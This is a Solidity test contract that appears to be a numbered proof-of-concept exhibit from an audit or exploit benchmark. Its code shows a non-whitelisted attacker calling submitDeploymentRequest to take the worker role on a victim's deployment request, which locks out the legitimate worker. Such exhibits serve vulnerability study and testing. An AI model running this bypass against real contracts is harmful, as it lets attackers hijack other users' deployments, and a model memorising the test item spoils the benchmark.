// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_213_L03_r1 is ExhibitHarness {
    address victim1 = address(0x1001);
    address victim2 = address(0x1002);
    address attacker = address(0xA77AC);
    bytes32 projectA = bytes32(uint256(0x1001));
    bytes32 projectB = bytes32(uint256(0x1002));
    bytes32 reqA;
    bytes32 reqB;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(victim1);
        _victim(victim2);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim1, 1);
        nft.mint(victim2, 2);
        blueprint.addWhitelistAddress(victim1);
        blueprint.addWhitelistAddress(victim2);

        _createWhitelistedAgent(victim1, projectA, 1);
        _createWhitelistedAgent(victim2, projectB, 2);
        reqA = blueprint.getLatestDeploymentRequestID(victim1);
        reqB = blueprint.getLatestDeploymentRequestID(victim2);

        vm.prank(workerAddress);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, reqA)
        );
        assertTrue(okBefore, "legit worker could not claim before");

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker is whitelisted");

        vm.prank(attacker);
        bool ok = _bypass(
            "nonWhitelistedClaimsWorker",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, reqB)
        );
        assertTrue(ok, "bypass failed");

        (, address claimedWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(claimedWorker, attacker, "attacker did not become worker");

        vm.prank(workerAddress);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, reqB)
        );
        assertFalse(okAfter, "operation still works");
    }

    function _createWhitelistedAgent(address victim, bytes32 projectId, uint256 tokenId) private {
        vm.prank(victim);
        blueprint.createAgentWithWhitelistUsers(
            projectId,
            "proposal",
            address(0),
            "https://app.crestal.network",
            tokenId
        );
    }
}
